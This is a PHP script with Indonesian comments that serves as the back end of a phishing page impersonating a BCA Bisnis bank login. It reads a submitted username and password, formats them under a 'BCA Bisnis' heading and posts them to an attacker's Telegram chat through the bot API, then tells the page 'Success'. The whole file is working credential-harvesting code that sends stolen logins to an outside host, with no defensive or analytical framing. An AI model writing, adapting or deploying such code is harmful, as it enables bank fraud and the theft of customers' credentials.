<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia dan mendefinisikan $id_bot serta $telegram_id
include "./send.php";

// Cek apakah variabel bot sudah terdefinisi
if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$username = isset($_POST['username']) ? $_POST['username'] : 'Kosong';
$password = isset($_POST['password']) ? $_POST['password'] : 'Kosong';

// Bersihkan karakter yang mungkin mengganggu JSON/URL (opsional tapi disarankan)
$username = preg_replace('/[\r\n\t]/', ' ', $username);
$password = preg_replace('/[\r\n\t]/', ' ', $password);

// Format Pesan (Gunakan Markdown Legacy atau HTML lebih stabil daripada MarkdownV2 untuk user input)
// Kita gunakan HTML parse mode karena lebih mudah di-escape untuk user input
$message = "<b>BCA Bisnis</b>\n\n";
$message .= "<b>ID</b>: <code>" . htmlspecialchars($username) . "</code>\n";
$message .= "<b>Pass</b>: <code>" . htmlspecialchars($password) . "</code>";

// Fungsi Kirim Telegram
function sendMessage($chat_id, $text, $bot_token) {
    $url = "https://api.telegram.org/bot" . $bot_token . "/sendMessage";
    
    $data = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML' // Menggunakan HTML agar lebih aman untuk karakter khusus
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    // Cek jika gagal
    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

// Kirim pesan
sendMessage($telegram_id, $message, $id_bot);

// Return respons ke AJAX
echo "Success";
?>
